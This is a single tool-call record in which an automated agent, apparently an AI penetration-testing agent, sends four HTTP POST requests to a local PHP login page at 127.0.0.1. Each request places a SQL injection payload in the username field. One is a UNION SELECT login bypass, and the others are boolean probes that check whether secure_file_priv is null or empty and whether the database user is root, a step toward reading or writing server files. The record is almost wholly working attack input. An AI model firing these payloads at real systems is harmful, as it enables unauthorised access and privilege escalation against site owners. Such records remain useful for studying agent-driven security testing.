# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"union_plain_pwd","params":{"form":{"password":"pass1234","submit":"submit","username":"x' UNION SELECT 'pass1234' -- -"},"max-body-size":1024,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"检测明文密码比较","tool_name":"do_http_request"},{"identifier":"sfp_is_null","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT @@secure_file_priv) IS NULL -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"探测 secure_file_priv 是否 NULL","tool_name":"do_http_request"},{"identifier":"sfp_empty","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT @@secure_file_priv)='' -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"探测 secure_file_priv 是否为空","tool_name":"do_http_request"},{"identifier":"db_user_root","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT CURRENT_USER) LIKE 'root@%' -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"探测数据库当前用户是否为 root","tool_name":"do_http_request"}],"identifier":"probe_plain_and_file_priv"}
```

